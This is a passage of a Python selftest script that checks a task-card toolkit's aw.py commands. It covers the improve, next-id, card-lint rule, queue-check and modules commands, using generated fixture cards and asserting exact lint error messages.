    rc, lo = sh([sys.executable, "-I", "-B", "tools/learn.py"], cwd=I)
    check("learn.py on a fresh install: LEARN OK and it writes no LEARN_latest.md", rc == 0 and lo.strip().splitlines()[-1] == "LEARN OK" and not (I / ".hermes/plans/LEARN_latest.md").exists(), lo)
    fbp = I / ".hermes/plans/ARCHITECT_FEEDBACK.md"; ppp = I / ".hermes/plans/PROPOSALS.md"
    fbp.write_text(fbp.read_text(encoding="utf-8") + "\n## 2026-10-31 | F-001 | skips RED | OPEN\n\n## 2026-11-01 | F-002 | Skips RED | APPLIED\n"
                   "\n## 2026-11-02 | F-003 | other | OPEN\n\n## 2026-11-03 | status F-003 | CLOSED\n\n## 2026-11-04 | F-004 | third | IGNORED\n"
                   "\n## 2026-11-05 | F-005 | fifth | OPEN\n\n## 2026-11-06 | note about F-005 | no status word here\n", encoding="utf-8", newline="\n")
    ppp.write_text(ppp.read_text(encoding="utf-8") + "| P-01 | 2026-11-02 | a | F-001 | architect | ACCEPTED | - |\n| P-02 | 2026-11-02 | b | F-004 | author | VERIFIED | m |\n", encoding="utf-8", newline="\n")
    before = {p: p.read_bytes() for p in (fbp, ppp)}
    rc, out = aw(I, "improve")
    check("improve: OPEN F-001 and F-005 and IGNORED F-004 are actions, F-003 is closed by the later entry",
          "open-correction F-001" in out and "open-correction F-005" in out and "ignored-correction F-004" in out and "F-003" not in out, out)
    check("improve: same topic twice (case-insensitive) => repeated-error; ACCEPTED proposal not VERIFIED => action",
          "repeated-error 'skips red' F-001,F-002" in out and "proposal P-01" in out and "P-02" not in out, out)
    check("improve: last line counts the actions (5) and the command writes nothing",
          out.strip().splitlines()[-1] == "IMPROVE ACTION 5" and all(p.read_bytes() == b for p, b in before.items()), out)
    ppp.write_text(ppp.read_text(encoding="utf-8") + "\nStatuses 2026-11-07: P-01 -> VERIFIED (measured)\n", encoding="utf-8", newline="\n")
    rc, out = aw(I, "improve")
    check("improve: a later prose line `P-01 -> VERIFIED` closes the proposal (4 actions left)", "proposal P-01" not in out and out.strip().splitlines()[-1] == "IMPROVE ACTION 4", out)
    ppp.write_text(ppp.read_text(encoding="utf-8").replace("\nStatuses 2026-11-07: P-01 -> VERIFIED (measured)\n", "\n"), encoding="utf-8", newline="\n")

    F = work / "fresh_ids"   # a real fresh install: the shared P already contains T-001..T-005
    subprocess.run([sys.executable, str(KIT / "init_project.py"), str(F), "--name", "x"], capture_output=True)
    rc7, out7 = aw(F, "next-id", "T")
    check("next-id T on a fresh install is T-001", rc7 == 0 and out7.strip() == "T-001", out7)
    (F / ".hermes/plans/PLAYBOOK.md").write_text((F / ".hermes/plans/PLAYBOOK.md").read_text(encoding="utf-8") + chr(10) + "see T-999 in prose" + chr(10), encoding="utf-8", newline="")
    rc8, out8 = aw(F, "next-id", "T")
    check("next-id ignores an id quoted in prose (only register rows count)", rc8 == 0 and out8.strip() == "T-001", out8)
    rc, out = aw(P, "next-id", "ZZ")
    check("RED: next-id with an unknown kind -> usage error", rc == 2 and "unknown id kind" in out, out)

    # ---- card-lint
    C = P / ".hermes/plans/cards"
    C.mkdir(parents=True, exist_ok=True)
    good_card = """# T-020 — add a parser guard test
Status: TODO | Lane: ROTE | Depends: - | Module: - | Author decisions needed: none

## GOAL
After this card `src/guard.py` exists and the suite proves it, by `bash tools/gate.sh T-020` -> `GATE OK count=3 min=3`.

## OWNS
- src/guard.py

## READ-ONLY
- everything else, in particular `tools/aw.py`

## PRE-FLIGHT
| # | Command | Expected |
|---|---|---|
| 1 | `timeout --signal=KILL 590 bash tools/gate.sh pre-T-020` | `GATE OK count=3 min=3` |
| 2 | `timeout --signal=KILL 120 python3 -I -B tools/aw.py integrity` | `INTEGRITY OK` |

## BACKUP
`timeout --signal=KILL 120 python3 -I -B tools/aw.py start T-020`
NEW: src/guard.py

## STEPS
| # | Action | Expected |
|---|---|---|
| 1 | write `<src/guard.py>` with a quoted heredoc | `file exists` |

## RED PROOF
n/a - the file is new and has no prior behaviour to fail.

## GATE
CHAIN: ran=3 +0 -> ran=3 (MEASURED)
| # | Command | Expected |
|---|---|---|
| 1 | `timeout --signal=KILL 590 bash tools/gate.sh T-020` | `GATE OK count=3 min=3` |
| 2 | `timeout --signal=KILL 300 env OWNS='src/guard.py' bash tools/re_audit.sh T-020` | `AUDIT PASS` |

## INVARIANTS
- no frozen file, no new dependency, no commit, no baseline or ratchet move

## STOP
Mismatch, file outside OWNS, gate below floor => ROLLBACK, FAIL format, `--ask`.

## ROLLBACK
`python3 -I -B tools/aw.py restore T-020` => `RESTORED 0 file(s) from backups/T-020/`; list `CREATED src/guard.py`.

## EVIDENCE
gate_output/T-020.txt + WORKLOG entry with `date -Iseconds`.

## AFTER
Architect: no re-baseline; ratchet rises once to the queue `final=`.
"""
    (C / "T-020.md").write_text(good_card, encoding="utf-8", newline="")
    rc, out = aw(P, "card-lint", "T-020")
    check("card-lint: a conforming card -> CARD-LINT OK errors=0", rc == 0 and "CARD-LINT OK errors=0" in out, out)
    (C / "T-021.md").write_text(good_card.replace("T-020", "T-021").replace("## STOP", "## STOPPED"), encoding="utf-8", newline="")
    rc, out = aw(P, "card-lint", "T-021")
    check("RED: card-lint catches a missing required heading", rc == 1 and "L05" in out and "missing H2" in out, out)
    (C / "T-022.md").write_text(good_card.replace("T-020", "T-022").replace("src/guard.py", "<PATH>"), encoding="utf-8", newline="")
    rc, out = aw(P, "card-lint", "T-022")
    check("RED: card-lint catches an unfilled placeholder", rc == 1 and "L06" in out, out)
    (C / "T-023.md").write_text(good_card.replace("T-020", "T-023").replace("## OWNS\n- src/guard.py", "## OWNS\n- tools/aw.py"), encoding="utf-8", newline="")
    rc, out = aw(P, "card-lint", "T-023")
    check("RED: card-lint refuses an OWNS over the frozen core", rc == 1 and "L08" in out, out)
    (C / "T-024.md").write_text(good_card.replace("T-020", "T-024").replace("NEW: src/guard.py", "NEW: none")
                                .replace("| 1 | write `<src/guard.py>` with a quoted heredoc | `file exists` |",
                                                  "| 1 | `python3 -I -B tools/aw.py patch src/guard.py o.txt n.txt` | `PATCH OK` |"), encoding="utf-8", newline="")
    rc, out = aw(P, "card-lint", "T-024")
    check("RED: card-lint catches a write with neither backup nor NEW:", rc == 1 and "L11" in out, out)
    (C / "T-025.md").write_text(good_card.replace("T-020", "T-025") + "\n```bash\nif true; then echo unterminated\n```\n", encoding="utf-8", newline="")
    rc, out = aw(P, "card-lint", "T-025")
    check("RED: card-lint runs bash -n on every fenced block", "L23" in out and ("bash -n" in out or "no bash" in out), out)
    rc, out = aw(P, "card-lint", "T-404")
    check("RED: card-lint for a missing card -> exit 2 + the path", rc == 2 and "CARD-LINT ERROR card not found" in out, out)
    tl = P / ".hermes/plans/TASK_CARD.template.md"
    rc, out = aw(P, "card-lint", str(tl))
    check("the shipped TASK_CARD.template.md must FAIL card-lint (it is a template, not a card)", rc == 1 and "CARD-LINT FAIL" in out, out)
    bad_id = good_card.replace("# T-020 —", "# T-026 —")
    (C / "T-027.md").write_text(bad_id, encoding="utf-8", newline="")
    rc, out = aw(P, "card-lint", "T-027")
    check("RED: card-lint catches a title id that differs from the file name", rc == 1 and "!= file name" in out, out)
    # 2.7.2 L47: a standalone ' & ' in a shell block of a worker card (the Hermes terminal refuses it; under LAW-3 `timeout` leads, so a heredoc body is scanned too)
    n0 = good_card.count("\n")
    (C / "T-040.md").write_text(good_card.replace("T-020", "T-040") + "\n```bash\ncat > src/guard.py <<'EOF'\n(echo missing & pause & exit /b 1)\nEOF\n```\n", encoding="utf-8", newline="")
    rc, out = aw(P, "card-lint", "T-040")
    check("RED: card-lint L47 refuses a standalone ' & ' in a shell block of a ROTE card, on the exact line (2.7.1 printed CARD-LINT OK)", rc == 1 and f"LINT ERROR L47 line {n0 + 4}:" in out and "errors=1" in out, out)
    (C / "T-041.md").write_text(good_card.replace("T-020", "T-041") + "\n```bash\ncat > src/guard.py <<'EOF'\necho a && echo b 2>&1 &>/dev/null\nEOF\n```\n", encoding="utf-8", newline="")
    rc, out = aw(P, "card-lint", "T-041")
    check("card-lint L47 leaves `&&`, `2>&1` and `&>` alone", rc == 0 and "L47" not in out and "CARD-LINT OK errors=0" in out, out)
    (C / "T-042.md").write_text(good_card.replace("T-020", "T-042") + "\n## DRY-RUN PROOF\n```bash\necho recorded & pause\n```\n", encoding="utf-8", newline="")
    rc, out = aw(P, "card-lint", "T-042")
    check("card-lint L47 ignores a pasted DRY-RUN PROOF transcript", "L47" not in out, out)
    # S-45 L48: a numbered command row without the LAW-3 prefix (mirrors .aw/checks.d/card_law3.py); `timeout ... env OWNS=` stays fit
    (C / "T-046.md").write_text(good_card.replace("T-020", "T-046").replace("`timeout --signal=KILL 120 python3 -I -B tools/aw.py integrity`", "`python3 -I -B tools/aw.py integrity`"), encoding="utf-8", newline="")
    rc, out = aw(P, "card-lint", "T-046")
    check("RED: card-lint L48 refuses a bare command row of a ROTE card, on the exact line", rc == 1 and "LINT ERROR L48 line " in out and out.count("L48") == 1 and "errors=1" in out, out)
    (C / "T-046.md").write_text(good_card.replace("T-020", "T-046"), encoding="utf-8", newline="")
    rc, out = aw(P, "card-lint", "T-046")
    check("card-lint L48 leaves prefixed rows, `timeout ... env OWNS=` and `write` rows alone", rc == 0 and "L48" not in out and "CARD-LINT OK errors=0" in out, out)
    # S-63 (AUD-85): L48 also judges the backtick command lines of BACKUP; NEW: lines stay alone
    (C / "T-046.md").write_text(good_card.replace("T-020", "T-046").replace("`timeout --signal=KILL 120 python3 -I -B tools/aw.py start T-046`", "`python3 -I -B tools/aw.py start T-046`"), encoding="utf-8", newline="")
    rc, out = aw(P, "card-lint", "T-046")
    check("RED: card-lint L48 refuses a bare BACKUP command line of a ROTE card, on the exact line", rc == 1 and "LINT ERROR L48 line " in out and out.count("L48") == 1 and "errors=1" in out, out)
    (C / "T-046.md").write_text(good_card.replace("T-020", "T-046"), encoding="utf-8", newline="")

    # S-83 L50 / S-120 L52 (PLAN 1778-1788, 3141-3151): the plan fixture lives in P (saved and restored), the cards are removed after the checks
    PLF = P / ".hermes/plans/PLAN_latest.md"; plb = PLF.read_bytes() if PLF.is_file() else None
    PLF.write_text("# PLAN fx\n### S-90 step\nfiller\nsee S-90 again\nEXPECT S-90 gate = 61\nS-90b is another step\nS-9 other\n", encoding="utf-8", newline="")
    EXL = "EXPECT S-90 gate = 61"
    def l5(nm, refs, line1="S-90 add a parser guard test", lane="ROTE", proof=None, fence=False):
        t = good_card.replace("T-020", nm).replace("add a parser guard test", line1).replace("Lane: ROTE", "Lane: " + lane)
        if refs: t = t.replace("\n\n## OWNS", "\n\nPlan refs: " + refs + "\n\n## OWNS")
        if fence: t = t.replace("\n\n## OWNS", "\n\n```\n" + EXL + "\n```\n\n## OWNS")
        if proof is not None: t += "\n## DRY-RUN PROOF\n```\n" + proof + "\n```\n"
        (C / f"{nm}.md").write_text(t, encoding="utf-8", newline="")
        rc_, out_ = aw(P, "card-lint", nm); return rc_, out_, t.split("\n").index("Plan refs: " + refs) + 1 if refs else 1
    ra, oa, ka = l5("T-061", "2,4"); rb, ob, kb = l5("T-062", None); rc3, oc3, kc = l5("T-063", None, proof="Plan refs: 2,4,5")
    check("RED: card-lint L50 (S-83): a card whose line 1 names S-90 must cite every PLAN line naming it (whole token: S-90b and S-9 lines do not count): a partial `Plan refs:` -> ERROR on that line naming the missing 5; no line -> ERROR at line 1 naming 2,4,5; a `Plan refs:` inside DRY-RUN PROOF does not count",
          ra == 1 and f"LINT ERROR L50 line {ka}: Plan refs lacks PLAN_latest.md:5 (lines naming S-90) -> read each line, cite it" in oa
          and rb == 1 and "LINT ERROR L50 line 1: Plan refs lacks PLAN_latest.md:2,4,5 (lines naming S-90) -> read each line, cite it" in ob
          and rc3 == 1 and "LINT ERROR L50 line 1: Plan refs lacks PLAN_latest.md:2,4,5 (lines naming S-90)" in oc3, (oa, ob, oc3))
    r1, o1, _k = l5("T-064", "2,4,5", proof=EXL); r2, o2, _k = l5("T-065", None, line1="add a parser guard test"); r3, o3, _k = l5("T-066", "7", line1="S-9 add a parser guard test")
    check("card-lint L50 (S-83): a complete `Plan refs: 2,4,5` -> no L50 (CARD-LINT OK errors=0); a line 1 without an S-id -> no L50; `S-9` is not found inside `S-90` -> `Plan refs: 7` is complete",
          r1 == 0 and "L50" not in o1 and "CARD-LINT OK errors=0" in o1 and r2 == 0 and "L50" not in o2 and r3 == 0 and "L50" not in o3, (o1, o2, o3))
    rs, os_, _k = l5("T-067", "2,4", lane="SPEC"); rp, op, kp = l5("T-068", "2,4,5,99")
    check("card-lint L50 (S-83): a SPEC card with a partial `Plan refs:` -> WARN, no ERROR L50 (L48's split); a cited number past the end of PLAN_latest.md (99 of 7 lines) -> WARN `Plan refs cites PLAN_latest.md:99 which names none of S-90`, never accepted silently",
          "LINT WARN L50 line " in os_ and "LINT ERROR L50" not in os_ and f"LINT WARN L50 line {kp}: Plan refs cites PLAN_latest.md:99 which names none of S-90" in op and "LINT ERROR L50" not in op, (os_, op))
    ra, oa, ka = l5("T-071", "2,4,5", proof=EXL)
    check("card-lint L52 (S-120): the cited EXPECT line (PLAN_latest.md:5) appears verbatim inside DRY-RUN PROOF -> no L52", ra == 0 and "L52" not in oa, oa)
    rb, ob, kb = l5("T-072", "2,4,5", proof="gate = 61"); rc3, oc3, kc = l5("T-073", "2,4,5", fence=True); rd_, od, kd = l5("T-074", "2,4,5", lane="SPEC", proof="x")
    want = lambda k: f"LINT ERROR L52 line {k}: DRY-RUN PROOF lacks PLAN_latest.md:5 EXPECT line -> copy it verbatim"
    check("RED: card-lint L52 (S-120): the EXPECT line missing from DRY-RUN PROOF -> ERROR on the Plan refs line; the same line found in a fence OUTSIDE DRY-RUN PROOF does not count; a SPEC card gets an ERROR too (not waivable)",
          rb == 1 and want(kb) in ob and rc3 == 1 and want(kc) in oc3 and rd_ == 1 and want(kd) in od, (ob, oc3, od))
    re_, oe, _k = l5("T-075", "2,4", line1="add a parser guard test")
    check("card-lint L52 (S-120): no EXPECT line cited (`Plan refs: 2,4` on a card without an S-id, no DRY-RUN PROOF) -> no L52", re_ == 0 and "L52" not in oe, oe)
    for _n in range(61, 76):
        (C / f"T-0{_n}.md").unlink(missing_ok=True)
    PLF.write_bytes(plb) if plb is not None else PLF.unlink()

    # S-85 L51 (PLAN 1856-1867, 3153-3154): CHAIN ran=28 +3 -> ran=31 (before 28, after 31); cards T-076..T-078 are removed after the checks
    def l51(nm, gcount, lane="ROTE"):
        old = "| 1 | `timeout --signal=KILL 590 bash tools/gate.sh T-020` | `GATE OK count=3 min=3` |"
        assert good_card.count(old) == 1 and good_card.count("ran=3 +0 -> ran=3") == 1 and good_card.count("pre-T-020` | `GATE OK count=3") == 1
        t = (good_card.replace(old, old.replace("count=3", f"count={gcount}")).replace("ran=3 +0 -> ran=3", "ran=28 +3 -> ran=31")
             .replace("pre-T-020` | `GATE OK count=3", "pre-T-020` | `GATE OK count=28").replace("T-020", nm).replace("Lane: ROTE", "Lane: " + lane))
        (C / f"{nm}.md").write_text(t, encoding="utf-8", newline="")
        rc_, out_ = aw(P, "card-lint", nm); return rc_, out_, t.split("\n").index(old.replace("T-020", nm).replace("count=3", f"count={gcount}")) + 1
    r1, o1, k1 = l51("T-076", 28); r2, o2, _k = l51("T-077", 31); r3, o3, k3 = l51("T-078", 28, lane="SPEC")
    check("RED: card-lint L51 (S-85): CHAIN `ran=28 +3 -> ran=31` and a GATE gate.sh row expecting `count=28` -> exactly one ERROR L51 on that row naming 28 and 31 (the PRE-FLIGHT row `count=28` is L15's, not judged twice)",
          r1 == 1 and f"LINT ERROR L51 line {k1}: GATE count=28 != CHAIN ran=31 -> the gate runs after the card's tests are added" in o1 and o1.count("L51") == 1, o1)
    check("card-lint L51 (S-85): the same card with the GATE row expecting `count=31` (= ran=<after>) -> no L51", r2 == 0 and "L51" not in o2, o2)
    check("RED: card-lint L51 (S-85): a SPEC card with the GATE row `count=28` under `ran=28 +3 -> ran=31` -> WARN L51, never ERROR L51 (L48's split)",
          f"LINT WARN L51 line {k3}: GATE count=28 != CHAIN ran=31" in o3 and "LINT ERROR L51" not in o3, o3)
    for _n in (76, 77, 78):
        (C / f"T-0{_n}.md").unlink(missing_ok=True)

    # S-121 L53 (PLAN 3156-3161, P-28): fixture cards T-076..T-078 (removed after the checks); line numbers are computed, not typed
    def l53(nm, tail):
        t = good_card.replace("T-020", nm) + tail
        (C / f"{nm}.md").write_text(t, encoding="utf-8", newline=""); rc_, out_ = aw(P, "card-lint", nm); return rc_, out_, t.split("\n")
    r1, o1, t1 = l53("T-076", "\n## DRY-RUN PROOF\n```\na\n## DRY-RUN PROOF\n```\nb\n```\n")   # CHK-011's shape: 3 fence lines, the repeated heading sits inside a fence
    r2, o2, t2 = l53("T-077", "\n## ROLLBACK\nsecond\n")
    r3, o3, _t3 = l53("T-078", "\n```\n## ROLLBACK\n## GATE\n## ROLLBACK\n```\n")
    k1 = max(i for i, ln in enumerate(t1, 1) if ln.startswith("```")); k2 = [i for i, ln in enumerate(t2, 1) if ln == "## ROLLBACK"][1]
    check("RED: card-lint L53 (S-121): a card with 3 lines starting with three backticks (CHK-011's shape) -> exactly one ERROR L53 at the last fence line, naming 3",
          r1 == 1 and f"LINT ERROR L53 line {k1}: 3 lines start with three backticks (odd) -> the last one, line {k1}, has no partner" in o1 and o1.count("L53") == 1, o1)
    check("RED: card-lint L53 (S-121): `## ROLLBACK` (a template H2 outside the 12 required ones, so L05 is silent) twice outside fences -> exactly one ERROR L53 at the second one",
          r2 == 1 and f"LINT ERROR L53 line {k2}: `## ROLLBACK` appears 2 times outside fences (first repeat: line {k2})" in o2 and o2.count("L53") == 1, o2)
    check("card-lint L53 (S-121): a card whose balanced fence holds the template headings `## ROLLBACK` and `## GATE` (twice) -> CARD-LINT OK, no L53 (fenced lines are not counted)",
          r3 == 0 and "L53" not in o3 and "CARD-LINT OK errors=0" in o3, o3)
    for _n in (76, 77, 78):
        (C / f"T-0{_n}.md").unlink(missing_ok=True)

    # S-128 L54-L57 (PLAN 63.2): fixture cards T-076/T-077 per rule (removed after the checks); fault -> exactly one ERROR of the rule, control -> CARD-LINT OK
    def lx(nm, edit):
        t = edit(good_card.replace("T-020", nm)); (C / f"{nm}.md").write_text(t, encoding="utf-8", newline=""); rc_, out_ = aw(P, "card-lint", nm); return rc_, out_, t.split("\n")
    S1 = "| 1 | write `<src/guard.py>` with a quoted heredoc | `file exists` |"; I2 = "| 2 | `timeout --signal=KILL 120 python3 -I -B tools/aw.py integrity` | `INTEGRITY OK` |"
    assert good_card.count(S1) == 1 and good_card.count(I2) == 1 and good_card.count("- src/guard.py\n\n## READ-ONLY") == 1
    ln_of = lambda ls, pre: next(i for i, x in enumerate(ls, 1) if x.startswith(pre))
    w54 = lambda f: (lambda t: t.replace(S1, S1 + "\n| 2 | `timeout --signal=KILL 60 bash -c \"echo ok > .hermes/plans/gate_output/" + f + "\"` | `ok` |"))
    r1, o1, t1 = lx("T-076", w54("T-076.txt")); r2, o2, _t2 = lx("T-077", w54("T-077.run.txt")); k = ln_of(t1, "| 2 | `timeout --signal=KILL 60 bash -c")
    check("RED: card-lint L54 (S-128): a STEPS command writing gate_output/T-076.txt while a GATE row runs `tools/gate.sh T-076` -> exactly one ERROR L54 naming the owned file",
          f"LINT ERROR L54 line {k}: write target '.hermes/plans/gate_output/T-076.txt' is the file gate.sh T-076 owns (gate_output/T-076.txt) -> write gate_output/T-076.<suffix>.txt" in o1 and o1.count("L54") == 1, o1)
    check("card-lint L54 (S-128): the same card writing gate_output/T-077.run.txt -> CARD-LINT OK, no L54", r2 == 0 and "L54" not in o2 and "CARD-LINT OK errors=0" in o2, o2)
    pr = lambda ln: (lambda t: t + "\n## DRY-RUN PROOF\n```\n" + ln + "\n```\n")
    r1, o1, t1 = lx("T-076", pr("INTEGRITY FAIL 1: ZERO fixture_check=1")); r2, o2, _t2 = lx("T-077", pr("INTEGRITY OK frozen=0 metrics=0 core=1")); k = ln_of(t1, "INTEGRITY FAIL")
    check("RED: card-lint L55 (S-128): a PRE-FLIGHT row expects INTEGRITY OK and the DRY-RUN PROOF has a line `INTEGRITY FAIL ...` -> exactly one ERROR L55 at that line",
          f"LINT ERROR L55 line {k}: DRY-RUN PROOF line 'INTEGRITY FAIL 1: ZERO fixture_check=1' contradicts the row expecting INTEGRITY OK" in o1 and o1.count("L55") == 1, o1)
    check("card-lint L55 (S-128): the same card whose proof line is `INTEGRITY OK ...` -> CARD-LINT OK, no L55", r2 == 0 and "L55" not in o2 and "CARD-LINT OK errors=0" in o2, o2)
    (P / "hf.txt").write_bytes(b"hello\n"); real = __import__("hashlib").sha256(b"hello\n").hexdigest()[:12]; bad = real[:11] + ("0" if real[11] != "0" else "1")
    s56 = lambda h: (lambda t: t.replace(I2, I2 + "\n| 3 | `timeout --signal=KILL 30 sha256sum hf.txt` | one line starting `" + h + "` |"))
    r1, o1, t1 = lx("T-076", s56(bad)); r2, o2, _t2 = lx("T-077", s56(real)); k = ln_of(t1, "| 3 | `timeout --signal=KILL 30 sha256sum")
    check("RED: card-lint L56 (S-128): a PRE-FLIGHT `sha256sum hf.txt` row pins a prefix that is not the file's sha256 -> exactly one ERROR L56 naming the real 12-char prefix",
          f"LINT ERROR L56 line {k}: sha256sum hf.txt expects `{bad}` but the file's sha256 starts {real} -> pin `{real}`" in o1 and o1.count("L56") == 1, o1)
    check("card-lint L56 (S-128): the same row pinning the real 12-char prefix -> CARD-LINT OK, no L56", r2 == 0 and "L56" not in o2 and "CARD-LINT OK errors=0" in o2, o2)
    (P / "hf.txt").unlink()
    o57 = lambda b: (lambda t: t.replace("- src/guard.py\n\n## READ-ONLY", b + "\n\n## READ-ONLY"))
    r1, o1, t1 = lx("T-076", o57("- src/guard.py (NEW)")); r2, o2, _t2 = lx("T-077", o57("- src/guard.py")); k = ln_of(t1, "- src/guard.py (NEW)")
    check("RED: card-lint L57 (S-128): the OWNS bullet `- src/guard.py (NEW)` has text after the path -> exactly one ERROR L57 at that bullet",
          f"LINT ERROR L57 line {k}: OWNS bullet has text after the path ('(NEW)') -> one path per bullet, no comment; NEW goes to the BACKUP `NEW:` line" in o1 and o1.count("L57") == 1, o1)
    check("card-lint L57 (S-128): the bullet `- src/guard.py` alone -> CARD-LINT OK, no L57", r2 == 0 and "L57" not in o2 and "CARD-LINT OK errors=0" in o2, o2)
    # S-149 L58/L59 (PLAN 73): heredoc size and row timeouts; fixture cards T-076/T-077 (removed below)
    def hdn(n): # body of exactly n bytes: lines of 79 chars + LF
        full, rest = divmod(n, 80); body = ("x" * 79 + "\n") * full + (("x" * (rest - 1) + "\n") if rest else ""); return body
    h58 = lambda n: (lambda t: t.replace(S1, S1 + "\n\n```bash\ncat > src/guard.py <<'EOF'\n" + hdn(n) + "EOF\n```"))
    r1, o1, t1 = lx("T-076", h58(4001)); r2, o2, _t2 = lx("T-077", h58(4000)); k = ln_of(t1, "cat > src/guard.py <<")
    check("RED: card-lint L58 (S-149): a fenced STEPS heredoc whose body is 4001 B -> exactly one ERROR L58 at the opener line", f"LINT ERROR L58 line {k}: heredoc body is 4001 B, over 4000 -> a worker re-types it (F-04, F-46): keep the bytes in a payload file and `cp` it" in o1 and o1.count("L58") == 1, o1)
    check("card-lint L58 (S-149): the same heredoc at exactly 4000 B -> CARD-LINT OK, no L58", r2 == 0 and "L58" not in o2 and "CARD-LINT OK errors=0" in o2, o2)
    g59 = "| 1 | `timeout --signal=KILL 590 bash tools/gate.sh pre-T-020` |"; assert good_card.count("| 1 | `timeout --signal=KILL 590 bash tools/gate.sh pre-T-020` |") == 1
    r1, o1, t1 = lx("T-076", lambda t: t.replace("KILL 590 bash tools/gate.sh pre", "KILL 900 bash tools/gate.sh pre")); r2, o2, _t2 = lx("T-077", lambda t: t.replace("KILL 590 bash tools/gate.sh pre", "KILL 590 bash tools/gate.sh pre")); k = ln_of(t1, g59.replace("590", "900")[:30])
    check("RED: card-lint L59 (S-149): a PRE-FLIGHT row `timeout --signal=KILL 900 bash tools/gate.sh` -> exactly one ERROR L59 at that row naming 900", f"LINT ERROR L59 line {k}: timeout --signal=KILL 900 is over 590 -> the Hermes foreground limit is 600 s; use 590 at most" in o1 and o1.count("L59") == 1, o1)
    r3, o3, _t3 = lx("T-078", lambda t: t.replace("KILL 590 bash tools/gate.sh pre", "KILL 120 bash tools/gate.sh pre"))
    r4, o4, _t4 = lx("T-079", lambda t: t.replace("KILL 590 bash tools/gate.sh pre", "KILL 591 bash tools/gate.sh pre"))
    r5, o5, _t5 = lx("T-080", lambda t: t.replace("KILL 590 bash tools/gate.sh pre", "KILL 299 bash tools/gate.sh pre"))
    check("card-lint L59 (S-149): KILL 590 on a gate row -> CARD-LINT OK, no L59; KILL 120 on a gate row -> ERROR L59 `is under 300`", r2 == 0 and "L59" not in o2 and "CARD-LINT OK errors=0" in o2 and "is under 300 on a gate/audit/selftest row" in o3 and o3.count("L59") == 1
          and "timeout --signal=KILL 591 is over 590" in o4 and o4.count("L59") == 1 and "KILL 299 is under 300 on a gate/audit/selftest row" in o5 and o5.count("L59") == 1, (o2, o3, o4, o5))
    # S-164 (PLAN 83): a bare ``` fence in a command section counts as shell for L58 and _cmds (AUD-161, P-37 revise)
    hb = lambda n: (lambda t: t.replace(S1, S1 + "\n\n```\ncat > src/guard.py <<'EOF'\n" + hdn(n) + "EOF\n```"))
    r1, o1, t1 = lx("T-076", hb(4001)); k = ln_of(t1, "cat > src/guard.py <<")
    check("RED: card-lint L58 (S-164): a heredoc of 4001 B in a BARE ``` fence of STEPS -> exactly one ERROR L58 at the opener line", f"LINT ERROR L58 line {k}: heredoc body is 4001 B, over 4000" in o1 and o1.count("L58") == 1, o1)
    r2, o2, _t2 = lx("T-077", h58(4001)); r3, o3, _t3 = lx("T-078", lambda t: t.replace("## INVARIANTS", "## INVARIANTS\n\n```\ncat > src/guard.py <<'EOF'\n" + hdn(4001) + "EOF\n```", 1))
    check("card-lint L58 (S-164): the same 4001 B body in a ```bash fence -> the same single L58 (unchanged); in a bare fence outside the command sections (INVARIANTS) -> no L58", o2.count("L58") == 1 and "L58" not in o3, (o2, o3))
    # S-165 (AUD-164): L10 reads _cmds; a command in a bare fence of STEPS reaches it only through the _cmds lang tuple
    b10 = lambda sec: (lambda t: t.replace(sec, sec + "\n\n```\necho x > nowhere/out.txt\n```", 1))
    r1, o1, t1 = lx("T-076", b10("## STEPS")); k = ln_of(t1, "echo x > nowhere/out.txt"); r2, o2, _t2 = lx("T-077", b10("## INVARIANTS"))
    check("RED: card-lint L10 via _cmds (S-165): `echo x > nowhere/out.txt` in a BARE ``` fence of STEPS -> exactly one ERROR L10 at that line; the same fence under INVARIANTS -> no L10", f"LINT ERROR L10 line {k}: write target 'nowhere/out.txt' is outside OWNS" in o1 and o1.count("L10") == 1 and "L10" not in o2, (o1, o2))
    for _n in (76, 77, 78, 79, 80):
        (C / f"T-0{_n}.md").unlink(missing_ok=True)

    # ---- queue-check
    (C / "T-028.md").write_text(good_card.replace("T-020", "T-028"), encoding="utf-8", newline="")
    (C / "T-029.md").write_text(good_card.replace("T-020", "T-029").replace("ran=3 +0", "ran=3 +1")
                                .replace("src/guard.py", "src/guard2.py").replace("Depends: -", "Depends: T-028"), encoding="utf-8", newline="")
    QF = C / "QUEUE_2026-11-01.md"
    QF.write_text("""# QUEUE 2026-11-01 (stub written by selftest)
Chain: base=3 | T-028:+0 T-029:+1 | final=4
Run top to bottom. Questions -> QUESTIONS.md as `Q-NNN`, then continue.
Last line: `QUEUE DONE <n PASS> / <n FAIL> / <n STOP>`
""", encoding="utf-8", newline="")
    rc, out = aw(P, "queue-check", str(QF))
    check("queue-check: a coherent chain -> OK + the ratchet hint", rc == 0 and "QUEUE-CHECK OK chain=3" in out and "ratchet --raise 4" in out, out)
    QF.write_text(QF.read_text(encoding="utf-8").replace("T-028:+0", "T-028:+2").replace("final=4", "final=5"), encoding="utf-8", newline="")
    rc, out = aw(P, "queue-check", str(QF))
    check("RED: queue-check catches ran= that does not match the chain", rc == 1 and "ran=3 but the chain" in out, out)
    QF.write_text("Chain: base=3 | T-028:+0 T-999:+1 | final=4\n", encoding="utf-8", newline="")
    rc, out = aw(P, "queue-check", str(QF))
    check("RED: queue-check catches a missing card file", rc == 1 and "no card file" in out, out)
    QF.write_text("Chain: base=3 | T-028:+0 | final=9\n", encoding="utf-8", newline="")
    rc, out = aw(P, "queue-check", str(QF))
    check("RED: queue-check catches final != base+sum(k)", rc == 1 and "!= base+sum(k)" in out, out)
    QF.write_text("Chain: base=3 | T-028:+0 | final=3\n", encoding="utf-8", newline="")
    rc, out = aw(P, "queue-check", str(QF))
    check("queue-check (S-150): a queue without a QUEUE DONE line -> OK and no QUEUE-WARN about it", rc == 0 and "QUEUE-CHECK OK" in out and "QUEUE DONE" not in out, out)
    QF.write_text("Chain: base=3 | T-028:+0 | final=3\nQUEUE DONE 0 PASS / 0 FAIL / 0 STOP\n", encoding="utf-8", newline="")
    rc, out = aw(P, "queue-check", str(QF))
    check("queue-check (S-150): a queue carrying the QUEUE DONE placeholder -> still OK, plus `QUEUE-WARN QUEUE_2026-11-01.md carries a QUEUE DONE line: the outcome lives in WORKLOG`", rc == 0 and "QUEUE-CHECK OK" in out and "QUEUE-WARN QUEUE_2026-11-01.md carries a QUEUE DONE line: the outcome lives in WORKLOG" in out, out)

    # ---- modules
    MF = P / ".hermes/plans/MODULES.md"
    MF.write_text("""# MODULES
| ID | Module | Purpose | OWNS | Depends | Wave | Gate | Decides | Status |
|---|---|---|---|---|---|---|---|---|
| M-01 | core | the core | src/core/* | - | W-1 | gate | architect | TODO |
